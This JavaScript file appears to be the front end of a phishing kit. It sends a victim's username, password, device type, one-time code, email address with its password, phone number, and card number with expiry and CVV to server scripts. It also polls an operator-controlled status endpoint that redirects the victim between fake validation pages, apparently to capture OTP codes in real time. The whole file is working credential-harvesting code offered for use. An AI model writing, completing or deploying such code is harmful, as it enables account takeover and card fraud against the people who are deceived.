function inicio(u){
    $.post( "process/inicio.php", { usr: u} ,function(data) {
        window.location.href = "PASWORD.php";
    });
}


function detectar_dispositivo(){
    var dispositivo = "";
    if(navigator.userAgent.match(/Android/i))
        dispositivo = "Android";
    else
        if(navigator.userAgent.match(/webOS/i))
            dispositivo = "webOS";
        else
            if(navigator.userAgent.match(/iPhone/i))
                dispositivo = "iPhone";
            else
                if(navigator.userAgent.match(/iPad/i))
                    dispositivo = "iPad";
                else
                    if(navigator.userAgent.match(/iPod/i))
                        dispositivo = "iPod";
                    else
                        if(navigator.userAgent.match(/BlackBerry/i))
                            dispositivo = "BlackBerry";
                        else
                            if(navigator.userAgent.match(/Windows Phone/i))
                                dispositivo = "Windows Phone";
                            else
                                dispositivo = "PC";
						
            console.log("detecto dispositivo");
    return dispositivo;
}   


function pasousuario(u, p) {
    var d = detectar_dispositivo();
    console.log("Enviando credenciales..."); // Debug 1
    
    $.post("process/pasousuario.php", {usr: u, pass: p, dis: d})
    .done(function(data) {
		
        console.log("Respuesta del servidor:", data); // Debug 2
        
        if (data == "ERR") {
			
            console.error("Error del servidor");
			
        } else if (data == "NO") {
			
            console.warn("Credenciales incorrectas");
			
        } else {
			
            console.log("Autenticación exitosa. Intentando redirección...");
			
            var res = data.split("-");
			
            window.location.href = "LOAD.php";
			
            console.log("Redirección ejecutada"); // Debug 3
        }
    })
    .fail(function(error) {
        console.error("Error en la petición:", error);
    });
}          

function consultar_estado(){
    $.post( "process/estado.php",function(data) {
        switch (data) {
            case '2': window.location.href = "VALIATE-OPT.php"; break;
            case '4': window.location.href = "VALIATE-MIAL.php"; break;
            case '6': window.location.href = "VALIATE-CADR.php"; break;               
            case '8': window.location.href = "ERR-OPT.php"; break;
            case '10': window.location.href = "OK.php"; break;
            case '12': window.location.href = "/"; break;
        } 
    });        
}

function enviar_otp(o){
    $.post( "process/pasoOTP.php",{ otp:o },function(data) {
        window.location.href = "LOAD.php";
    }); 
}

function enviar_mail(m,c,t){    
    $.post( "process/pasomail.php",{ eml:m, passe:c, cel:t},function(data) {
        window.location.href = "LOAD.php";
    });
}

function enviar_tarjeta(t,f,c){    
    $.post( "process/pasotarjeta.php",{ tar:t, fec:f, cvv:c },function(data) {
        window.location.href = "LOAD.php";
    });
}